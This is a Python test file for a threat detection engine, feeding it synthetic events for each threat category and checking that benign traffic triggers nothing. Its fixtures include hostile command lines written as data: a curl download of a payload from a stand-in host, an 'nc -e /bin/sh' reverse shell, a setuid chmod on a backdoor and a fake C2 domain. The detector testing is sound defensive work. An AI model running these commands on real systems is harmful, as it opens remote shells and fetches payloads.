import json

from detection.behavior_engine import BehaviorEngine
from detection.behaviors import ALL_BEHAVIORS
from detection.engine import DetectionEngine
from detection.models import ThreatCategory
from detection.rule_engine import RuleEngine
from detection.rules import ALL_RULES
from detection.sink import RotatingJSONLWriter

from .factories import auth_event, file_event, iso, network_event, process_event, zeek_conn_event, zeek_dns_event


def _build_engine(output_dir):
    sink = RotatingJSONLWriter(directory=output_dir)
    return DetectionEngine(RuleEngine(ALL_RULES), BehaviorEngine(ALL_BEHAVIORS), sink), sink


def _all_category_scenario() -> list[dict]:
    events: list[dict] = []

    # PERSISTENCE (rule, single event)
    events.append(file_event("/Users/x/Library/LaunchAgents/evil.plist", timestamp=iso(0)))

    # SUSPICIOUS_DOWNLOAD (rule, single event)
    events.append(
        process_event("curl", "/usr/bin/curl", ["curl", "-o", "/tmp/payload.sh", "http://evil/x"], pid=300, timestamp=iso(1))
    )

    # REVERSE_SHELL (rule, single event)
    events.append(
        process_event("nc", "/usr/bin/nc", ["nc", "-e", "/bin/sh", "1.2.3.4", "4444"], pid=301, timestamp=iso(2))
    )

    # MALWARE_BEHAVIOR (rule, single event — masquerading)
    events.append(
        process_event(
            "com.apple.fakeupdate", "/tmp/.hidden/com.apple.fakeupdate", [], pid=302, timestamp=iso(3)
        )
    )

    # PRIVILEGE_ESCALATION (rule, single event)
    events.append(
        process_event("chmod", "/bin/chmod", ["chmod", "+s", "/tmp/backdoor"], pid=303, timestamp=iso(4))
    )

    # DNS_TUNNELING (rule, single event — anomalous shape)
    events.append(zeek_dns_event("kq83jf92mvle0za9x.evil-c2.net", timestamp=iso(5)))

    # PORT_SCANNING (behavior, 16 distinct ports from one pid within 60s)
    events.extend(
        network_event(9000, "10.0.0.5:50000", f"10.0.0.9:{4000 + i}", timestamp=iso(10 + i))
        for i in range(16)
    )

    # CREDENTIAL_ATTACK (behavior, 5 failures within 120s)
    events.extend(auth_event("alice", "failure", timestamp=iso(40 + i * 2)) for i in range(5))

    # LATERAL_MOVEMENT (behavior, success right after the failures above)
    events.append(auth_event("alice", "success", timestamp=iso(55)))

    # DATA_EXFILTRATION (behavior, cumulative bytes over threshold)
    events.extend(
        zeek_conn_event("10.0.0.5", 51000 + i, "203.0.113.9", 443, orig_bytes=6_000_000, timestamp=iso(60 + i * 5))
        for i in range(5)
    )

    return events


def test_every_threat_category_is_detected_at_least_once(tmp_path):
    input_dir = tmp_path / "normalized"
    input_dir.mkdir()
    output_dir = tmp_path / "detections"

    with open(input_dir / "normalized_events.jsonl", "w") as fh:
        for event in _all_category_scenario():
            fh.write(json.dumps(event) + "\n")

    engine, sink = _build_engine(output_dir)
    engine.run_once(input_dir)
    sink.close()

    lines = (output_dir / "detections.jsonl").read_text().strip().splitlines()
    detections = [json.loads(line) for line in lines]
    categories_seen = {d["category"] for d in detections}

    missing = {c.value for c in ThreatCategory} - categories_seen
    assert not missing, f"categories never detected: {missing}"

    for d in detections:
        assert 0 <= d["risk_score"] <= 100
        assert d["severity"] in {"info", "low", "medium", "high", "critical"}
        assert d["mitre_mapping"]
        assert d["evidence"]
        assert d["engine"] in {"rule", "behavior"}


def test_malformed_input_line_is_skipped_not_fatal(tmp_path):
    input_dir = tmp_path / "normalized"
    input_dir.mkdir()
    output_dir = tmp_path / "detections"
    (input_dir / "normalized_events.jsonl").write_text("{not valid json\n" + json.dumps(file_event("/tmp/x", timestamp=iso(0))) + "\n")

    engine, sink = _build_engine(output_dir)
    count = engine.run_once(input_dir)
    sink.close()

    assert count == 2
    assert engine.parse_errors == 1
    assert engine.events_processed == 1


def test_benign_traffic_produces_no_detections(tmp_path):
    input_dir = tmp_path / "normalized"
    input_dir.mkdir()
    output_dir = tmp_path / "detections"

    benign = [
        process_event("Safari", "/Applications/Safari.app/Contents/MacOS/Safari", ["Safari"], timestamp=iso(0)),
        network_event(1, "10.0.0.5:50000", "17.253.0.1:443", timestamp=iso(1)),
        auth_event("sohan", "success", timestamp=iso(2)),
        file_event("/Users/x/Documents/report.docx", timestamp=iso(3)),
    ]
    with open(input_dir / "normalized_events.jsonl", "w") as fh:
        for event in benign:
            fh.write(json.dumps(event) + "\n")

    engine, sink = _build_engine(output_dir)
    engine.run_once(input_dir)
    sink.close()

    output_file = output_dir / "detections.jsonl"
    assert not output_file.exists() or output_file.read_text().strip() == ""
